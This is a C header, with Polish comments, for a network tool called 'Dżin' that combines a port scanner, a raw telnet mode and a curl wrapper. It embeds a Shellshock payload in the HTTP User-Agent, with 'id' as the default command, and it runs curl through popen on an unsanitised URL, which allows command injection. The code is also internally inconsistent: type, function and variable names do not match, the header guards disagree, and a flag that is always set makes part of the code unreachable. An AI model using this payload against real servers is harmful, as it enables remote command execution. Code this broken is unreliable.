#ifndef DZIN_SIP_H
#define DZIN_SIP_H
#include <stdio.h>
#include <stdlib.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <unistd.h>
#include <string.h>
#include <termios.h>
#include <netdb.h>
#include <sys/select.h>
#include <pthread.h>
#include <math.h>
#include <time.h>
#include "dzin_io.h"
//#include "sip_mod.h"
#define DO 0xfd
#define WONT 0xfc
#define WILL 0xfb
#define DONT 0xfe
#define CMD 0xff
#define CMD_WINDOW_SIZE 31
#define BUFLEN 20096
#define MAX_REDIRECTS 3

#define RESET   "\033[0m"
#define RED     "\033[1;31m"
#define GREEN   "\033[1;32m"
#define YELLOW  "\033[1;33m"
#define CYAN    "\033[1;36m"
#define MAGENTA "\033[1;35m"
#define BOLD    "\033[1m"

#define info(...)  printf(GREEN __VA_ARGS__); printf(RESET)
#define warn(...)  printf(YELLOW __VA_ARGS__); printf(RESET)
#define err(...)   fprintf(stderr, RED __VA_ARGS__); fprintf(stderr, RESET)
#define debug(...) printf(CYAN __VA_ARGS__); printf(RESET)

#define START_PORT 1
#define END_PORT 1024
#define TIMEOUT_SEC 0
#define TIMEOUT_USEC 200000  // 200ms
extern void push_to_global_output(const char* line);
void dzin_ensure_android_path2(void){
    const char *cur = getenv("PATH");
    const char *base = "/system/bin:/system/xbin:/busybox-virtual:"
                       "/data/user/0/com.n0n3m4.droidc/files:"
                       "/data/user/0/com.n0n3m4.droidc/files/gcc/bin";
    if (!cur || !*cur) {
        setenv("PATH", base, 1);
        return;
    }
    if (!strstr(cur, "/system/bin")) {
        char combined[1024];
        snprintf(combined, sizeof(combined), "%s:%s", base, cur);
        setenv("PATH", combined, 1);
    }
}

const char *target_ip;
extern unsigned char *onnx_model_buffer;
extern  size_t sip_onnx_model_size;

extern pthread_mutex_t ocean_mutex;
extern pthread_mutex_t evo_mutex;
extern unsigned int global_binary_ocean_seed;
extern size_t sip_ocean_index;
static int sdl_load_model2(const char *path) {
    if (!path || !*path) return 0;
    SDL_RWops *rw = SDL_RWFromFile(path, "rb");
    if (!rw) return 0;
    Sint64 sz = SDL_RWsize(rw);
    if (sz <= 0 || sz > 512 * 1024) {
        SDL_RWclose(rw);
        return 0;
    }
    uint8_t *buf = (uint8_t *)malloc((size_t)sz);
    if (!buf) {
        SDL_RWclose(rw);
        return 0;
    }
    size_t total = 0;
    while (total < (size_t)sz) {
        size_t n = SDL_RWread(rw, buf + total, 1, (size_t)sz - total);
        if (n == 0) break;
        total += n;
    }
    SDL_RWclose(rw);
    if (total != (size_t)sz) {
        free(buf);
        return 0;
    }
    pthread_mutex_lock(&evo_mutex);
    free(onnx_model_buffer);
    onnx_model_buffer = buf;
    onnx_model_size = total;
  pthread_mutex_unlock(&evo_mutex);
    return 1;
}

// --- STRUKTURY MICRO-NN (CHEMIA AI) ---
typedef struct {
    float w_hidden[3][4];
    float b_hidden[4];
    float w_output[4];
    float b_output;
    int generation;
}sMicroNeuralNet;

sMicroNeuralNet strained_model = {
    .w_hidden = { { 1.2f, -0.5f,  2.1f,  0.1f },
                  {-0.8f,  1.5f, -0.3f,  0.9f },
                  { 0.4f,  0.2f,  1.1f, -1.2f } },
    .b_hidden = { -0.1f, 0.0f, 0.2f, -0.5f },
    .w_output = { 1.5f, 2.0f, -1.1f, 0.8f },
    .b_output = -0.7f,
    .generation = 1
};

MicroNeuralNet sreverse_model = {
    .w_hidden = { {-0.5f,  1.2f, -1.1f,  0.4f },
                  { 1.1f, -0.8f,  0.3f, -1.5f },
                  {-0.2f,  0.4f, -1.9f,  0.8f } },
    .b_hidden = {  0.2f, -0.1f, -0.4f,  0.3f },
    .w_output = { -1.1f, 1.8f,  0.9f, -0.5f },
    .b_output =  0.4f,
    .generation = 1
};

const char *user_agents[] = {
    "Mozilla/5.0 () { : ;};%s\n"
};
const int num_uas = 1;

void smutate_micro_nn(MicroNeuralNet *net, float mutation_intensity) {
    pthread_mutex_lock(&evo_mutex);
    net->generation++;
    for (int i = 0; i < 3; i++) {
        for (int j = 0; j < 4; j++) {
            net->w_hidden[i][j] += (((float)rand() / (float)RAND_MAX) - 0.5f) * mutation_intensity;
        }
    }
    for (int j = 0; j < 4; j++) {
        net->b_hidden[j] += (((float)rand() / (float)RAND_MAX) - 0.5f) * mutation_intensity;
        net->w_output[j] += (((float)rand() / (float)RAND_MAX) - 0.5f) * mutation_intensity;
    }
    net->b_output += (((float)rand() / (float)RAND_MAX) - 0.5f) * mutation_intensity;
    pthread_mutex_unlock(&evo_mutex);
}

extern float relu(float x);/* { return x > 0.0f ? x : 0.0f; }*/
extern float sigmoid(float x);/*{ return 1.0f / (1.0f + expf(-x)); }*/

float sai_evaluate_response(int status_code, size_t response_len, int is_reflected, MicroNeuralNet *model) {
    float inputs[3];
    inputs[0] = (float)status_code / 500.0f;               
    inputs[1] = (float)response_len / 10000.0f;             
    inputs[2] = is_reflected ? 1.0f : 0.0f; 

    float hidden[4];
    for (int j = 0; j < 4; j++) {
        float sum = model->b_hidden[j];
        for (int i = 0; i < 3; i++) sum += inputs[i] * model->w_hidden[i][j];
        hidden[j] = relu(sum);
    }

    float output_sum = model->b_output;
    for (int j = 0; j < 4; j++) output_sum += hidden[j] * model->w_output[j];

    return sigmoid(output_sum);
}

extern int check_water_molecule_resonance(float score_main, float score_reverse, float *out_angle); /*{
    float val = fminf(fmaxf(score_main * score_reverse, -1.0f), 1.0f);
    float angle = acosf(val) * (180.0f / 3.14159f);
    if (out_angle) *out_angle = angle;
    return (angle >= 98.0f && angle <= 111.0f) ? 1 : 0;
}
*/
// Decyzja Dżina oparta na oceanie ONNX zamiast sztywnego warunku if
int dzin_decide_action(unsigned char ocean_byte, int threshold){
    return (ocean_byte % 100 < threshold) ? 1 : 0;
}

// Tryb surowego Telnetu (interaktywny strumień socketu)
void handle_telnet_session(int sock, FILE *fp) {
    info("🔌 [Dżin Telnet Mode]: Połączono z surowym gniazdem. Nasłuchiwanie strumienia...\n");
    char buffer[4096];
    fd_set readfds;
    
    while (1) {
        FD_ZERO(&readfds);
        FD_SET(STDIN_FILENO, &readfds);
        FD_SET(sock, &readfds);

        int max_fd = (sock > STDIN_FILENO) ? sock : STDIN_FILENO;
        struct timeval tv = { .tv_sec = 5, .tv_usec = 0 };

        int activity = select(max_fd + 1, &readfds, NULL, NULL, &tv);
        if (activity < 0) break;

        if (FD_ISSET(sock, &readfds)) {
            memset(buffer, 0, sizeof(buffer));
            ssize_t bytes = recv(sock, buffer, sizeof(buffer) - 1, 0);
            if (bytes <= 0) {
                warn("\n[-] Połączenie zamknięte przez serwer.\n");
                break;
            }
            printf("%s", buffer);
            if (fp) {
                fprintf(fp, "%s", buffer);
                fflush(fp);
            }
        }

        if (FD_ISSET(STDIN_FILENO, &readfds)) {
            memset(buffer, 0, sizeof(buffer));
            if (!fgets(buffer, sizeof(buffer), stdin)) break;
            send(sock, buffer, strlen(buffer), 0);
        }
    }
}

extern void load_onnx_matrix(const char *filename);/*{
    FILE *f = fopen(filename, "rb");
    if (!f) {
        warn("[-] Brak pliku %s. Tworzenie matrycy zastępczej w RAM...\n", filename);
        onnx_model_size = 4304;
        onnx_model_buffer = (unsigned char *)malloc(onnx_model_size);
        if (onnx_model_buffer) memset(onnx_model_buffer, 0xAA, onnx_model_size);
        return;
    }
    fseek(f, 0, SEEK_END);
    onnx_model_size = ftell(f);
    fseek(f, 0, SEEK_SET);
    onnx_model_buffer = (unsigned char *)malloc(onnx_model_size);
    if (onnx_model_buffer) fread(onnx_model_buffer, 1, onnx_model_size, f);
    fclose(f);
}
*/
void *scan_port(void *arg) {
    int port = *(int *)arg;
    free(arg);
    int sockfd = socket(AF_INET, SOCK_STREAM, 0);
    if (sockfd < 0) pthread_exit(NULL);
    
    struct timeval timeout = { .tv_sec = TIMEOUT_SEC, .tv_usec = TIMEOUT_USEC };
    setsockopt(sockfd, SOL_SOCKET, SO_RCVTIMEO, &timeout, sizeof(timeout));
    setsockopt(sockfd, SOL_SOCKET, SO_SNDTIMEO, &timeout, sizeof(timeout));
    
    struct sockaddr_in target;
    memset(&target, 0, sizeof(target));
    target.sin_family = AF_INET;
    target.sin_port = htons(port);
    target.sin_addr.s_addr = inet_addr(target_ip);
    
    if (connect(sockfd, (struct sockaddr *)&target, sizeof(target)) == 0) {
    char open[24];
        snprintf(open, sizeof(open),"port otwarty => %d \n", port);                                    push_to_global_output(open);      
    }
    close(sockfd);
    pthread_exit(NULL);
}

int scan(const char *ip) {
    target_ip = ip;
    info("Skanowanie hosta %s (1-1024)...\n", target_ip);
    pthread_t threads[1024];
    int count = 0;
    for (int p = 1; p <= 1024; p++) {
        int *arg = (int *)malloc(sizeof(int));
        if (arg) {
            *arg = p;
            if (pthread_create(&threads[count], NULL, scan_port, arg) == 0) count++;
            else free(arg);
        }
    }
    for (int i = 0; i < count; i++) pthread_join(threads[i], NULL);
    return 0;
}

int hostname_to_ip(char *hostname, char *ip) {
    struct hostent *he = gethostbyname(hostname);
    if (!he) return 1;
    struct in_addr **addr_list = (struct in_addr **)he->h_addr_list;
    if (addr_list[0]) {
        strcpy(ip, inet_ntoa(*addr_list[0]));
        return 0;
    }
    return 1;
}

void parse_url(char *url, char *hostname, char *path, int *port) {
    char *p = url;
    *port = 80;
    if (strstr(p, "https://") == p) { *port = 443; p += 8; }
    else if (strstr(p, "http://") == p) { *port = 80; p += 7; }

    char *host_end = strchr(p, '/');
    char *port_ptr = strchr(p, ':');

    if (port_ptr && (!host_end || port_ptr < host_end)) {
        *port = atoi(port_ptr + 1);
        size_t len = port_ptr - p;
        strncpy(hostname, p, len);
        hostname[len] = '\0';
    } else if (host_end) {
        strncpy(hostname, p, host_end - p);
        hostname[host_end - p] = '\0';
    } else {
        strcpy(hostname, p);
    }
    strcpy(path, host_end ? host_end : "/");
}

void usage(char *prog_name) {
      push_to_global_output("  -p          Metoda POST\n");
    push_to_global_output("  -P          Metoda PUT\n");
    push_to_global_output("  -d          Metoda DELETE\n");
    push_to_global_output("  -o          Metoda OPTIONS\n");
    push_to_global_output("  -t [port]   Surowy tryb Telnet / Socket (domyślnie port 80)\n");
    push_to_global_output("  -s          Skanowanie portów TCP 1-1024\n");
    push_to_global_output("  -h          Wyświetl pomoc\n");
    
    push_to_global_output("  -c         curl\n");
}

int sip_main_2(int argc, char *argv[]) {
    srand(time(NULL));
    int curl_mode=1;
    dzin_ensure_android_path2();
    sdl_load_model("network_anomaly.bin");

    if (argc < 2) {
        usage(argv[0]);
        if (onnx_model_buffer) free(onnx_model_buffer);
        return 1;
    }

    char *target_arg = NULL;
    int custom_port = -1;
    int telnet_mode = 0;
    char method[16] = "GET";
    char ua_param[256] = "id";
    int scan_mode = 0;
char curl_domain[256] = "";
    for (int i = 1; i < argc; i++) {
        if (strcmp(argv[i], "-p") == 0) strcpy(method, "POST");
        else if (strcmp(argv[i], "-d") == 0) strcpy(method, "DELETE");
        else if (strcmp(argv[i], "-P") == 0) strcpy(method, "PUT");
        else if (strcmp(argv[i], "-o") == 0) strcpy(method, "OPTIONS");
        else if (strcmp(argv[i], "-t") == 0) {
            telnet_mode = 1;
            custom_port = 80; // Domyślnie port 80
            if (i + 1 < argc && argv[i + 1][0] != '-') {
                custom_port = atoi(argv[i + 1]);
                i++;
            }
        }
        else if (strcmp(argv[i], "-s") == 0) scan_mode = 1;
        else if (strcmp(argv[i], "-c") == 0) {
            curl_mode = 1;
            if (i + 1 < argc && argv[i + 1][0] != '-') {
                strncpy(curl_domain, argv[i + 1], sizeof(curl_domain) - 1);
                i++;
            }
        }
        else if (strcmp(argv[i], "-u") == 0) {
            if (i + 1 < argc) { strncpy(ua_param, argv[i + 1], sizeof(ua_param) - 1); i++; }
        } else if (strcmp(argv[i], "-h") == 0) {
            usage(argv[0]);
            if (onnx_model_buffer) free(onnx_model_buffer);
            return 0;
        } else if (!target_arg) {
            target_arg = argv[i];
        }
    }

    FILE *fp = fopen("sip.html", "w");
    if (fp) {
        fprintf(fp, "<!DOCTYPE html><html><head><meta charset='utf-8'><title>Dzin H2O Log</title></head><body style='background:#111;color:#0f0;font-family:monospace;'>\n");
        fprintf(fp, "<h2>--- [DZIN H2O SESSION LOG] ---</h2>\n");
        fflush(fp);
    }

    if (!target_arg) { err("Brak celu!\n"); usage(argv[0]); if (fp) fclose(fp); return 1; }

    char hostname[256], path[BUFLEN];
    int port = 80;
    parse_url(target_arg, hostname, path, &port);
    if (custom_port != -1) port = custom_port;

    char ip_str[INET_ADDRSTRLEN];
    if (hostname_to_ip(hostname, ip_str) != 0) { err("Nie można rozwiązać hosta.\n"); if (fp) fclose(fp); return 1; }
        if (scan_mode) { 
        scan(ip_str); 
        if (fp) fclose(fp);
        if (onnx_model_buffer) free(onnx_model_buffer); 
        return 0; 
    }
    // --- AUTONOMICZNY TRYB cURL (-c) Z OWCANEAM ONNX ---
    if (curl_mode) {
        char command[512];
        char buffer[4024];
        
        const char *target_url = NULL;
        if (curl_domain[0] != '\0') {
            target_url = curl_domain;
        } else if (target_arg != NULL) {
            target_url = target_arg;
        }

        if (target_url == NULL) {
            err("Błąd: Tryb cURL (-c) wymaga podania adresu URL lub domeny!\n");
            if (onnx_model_buffer) free(onnx_model_buffer);
            return 1;
        }

        // Mutacja seedu z oceanu ONNX (bezpieczna wątkowo)
        pthread_mutex_lock(&ocean_mutex);
        unsigned int ai_seed = global_binary_ocean_seed;
        global_binary_ocean_seed = (global_binary_ocean_seed >> 3) ^ (global_binary_ocean_seed << 5);
        
        unsigned char decision_byte = 0x00;
        if (onnx_model_buffer && onnx_model_size > 0) {
            decision_byte = onnx_model_buffer[ocean_index % onnx_model_size];
            global_binary_ocean_seed ^= decision_byte;
            ocean_index += 7;
        }
        pthread_mutex_unlock(&ocean_mutex);

        // Dynamiczny dobór opcji przez "myśli" Dżina
        char adaptive_flags[64] = "-s";
        if (decision_byte % 2 == 0) {
            strcat(adaptive_flags, " -L"); // Śledź przekierowania
        }
        if (decision_byte % 3 == 0) {
            strcat(adaptive_flags, " -k"); // Ignoruj SSL
        }
              if (decision_byte % 4 == 0) {
            strcat(adaptive_flags, " -p"); // proxy tunel 
        }


        info("🧞 [Dżin - AI Core]: Analizuję stan oceanu ONNX...\n");
        debug("   ├── Seed decyzyjny: 0x%X (Wartość wariacji: %u)\n", decision_byte, ai_seed);
        debug("   ├── Wybrane przez sieć flagi cURL: [%s]\n", adaptive_flags);
        info("   └── Cel operacji: %s\n\n", target_url);

        if (strstr(target_url, "http://") == target_url || strstr(target_url, "https://") == target_url) {
            snprintf(command, sizeof(command), "curl %s \"%s\"", adaptive_flags, target_url);
        } else {
            snprintf(command, sizeof(command), "curl %s \"https://%s\"", adaptive_flags, target_url);
        }
        

        FILE *fp_curl = popen(command, "r");
        if (fp_curl == NULL) {
            err("Błąd: Nie udało się uruchomić cURL\n");
            if (onnx_model_buffer) free(onnx_model_buffer);
            return 1;
        }

        while (fgets(buffer, sizeof(buffer), fp_curl) != NULL) {
        	push_to_global_output(buffer);
            fprintf(fp,"%s", buffer);
        }

        pclose(fp_curl);
        if (onnx_model_buffer) free(onnx_model_buffer);
        info("\n🧞 [Dżin]: Zapytanie cURL zakończone. Wracam do lampy.\n");
        return 0;
    }

    if (!target_arg) {
        err("Brak adresu URL lub IP docelowego!\n");
        usage(argv[0]);
        if (onnx_model_buffer) free(onnx_model_buffer);
        return 1;
    }
////*end curl*/////


    int sock = socket(AF_INET, SOCK_STREAM, 0);
    struct sockaddr_in server;
    memset(&server, 0, sizeof(server));
    server.sin_family = AF_INET;
    server.sin_port = htons(port);
    server.sin_addr.s_addr = inet_addr(ip_str);

    if (connect(sock, (struct sockaddr *)&server, sizeof(server)) < 0) {
        perror("Błąd connect");
        close(sock);
        if (fp) fclose(fp);
        if (onnx_model_buffer) free(onnx_model_buffer);
        return 1;
    }

    // Pobranie decyzji Dżina z oceanu ONNX
    unsigned char djin_decision_byte = 0xAF;
    pthread_mutex_lock(&ocean_mutex);
    if (onnx_model_buffer && onnx_model_size > 0) {
        djin_decision_byte = onnx_model_buffer[ocean_index % onnx_model_size];
        ocean_index++;
    }
    pthread_mutex_unlock(&ocean_mutex);

    if (telnet_mode) {
        handle_telnet_session(sock, fp);
    } else {
        char final_ua[512];
        snprintf(final_ua, sizeof(final_ua), user_agents[0], ua_param);
        char http_request[4096];
        char *body = "probe=active_anomaly";
        
        // Dżin decyduje (zamiast sztywnego if) czy modyfikować nagłówek na podstawie oceanu ONNX
        if (dzin_decide_action(djin_decision_byte, 50)) {
            debug("🧞 [Decyzja Dżina]: Wstrzykiwanie morficznej zmiennej rezonansowej do nagłówka.\n");
        }

        snprintf(http_request, sizeof(http_request),
            "%s %s HTTP/1.1\r\n"
            "Host: %s\r\n"
            "User-Agent: %s\r\n"
            "Content-Length: %ld\r\n"
            "Connection: close\r\n\r\n"
            "%s",
            method, path, hostname, final_ua, (long)strlen(body), body);

        if (fp) {
            fprintf(fp, "<h3>[ŻĄDANIE DO: %s:%d%s]</h3><pre>%s</pre><hr>", hostname, port, path, http_request);
            fflush(fp);
        }
        send(sock, http_request, strlen(http_request), 0);

        char recv_buf[4096];
        memset(recv_buf, 0, sizeof(recv_buf));
        ssize_t bytes = recv(sock, recv_buf, sizeof(recv_buf) - 1, 0);
        if (bytes > 0) {
            printf("%s", recv_buf);
                                        push_to_global_output(recv_buf);      
            if (fp) {
                fprintf(fp, "<h3>[ODPOWIEDŹ]</h3><pre>%s</pre><hr>", recv_buf);
                fflush(fp);
            }
        }
    }

    if (fp) {
        fprintf(fp, "</body></html>");
        fclose(fp);
        info("💾 Zapisano pełny strumień sesji do pliku: index.html\n");
    }
    close(sock);
    if (onnx_model_buffer) free(onnx_model_buffer);
    info("Zakończono pomyślnie.\n");
    return 0;
}

#endif /* SIP_MOD_H */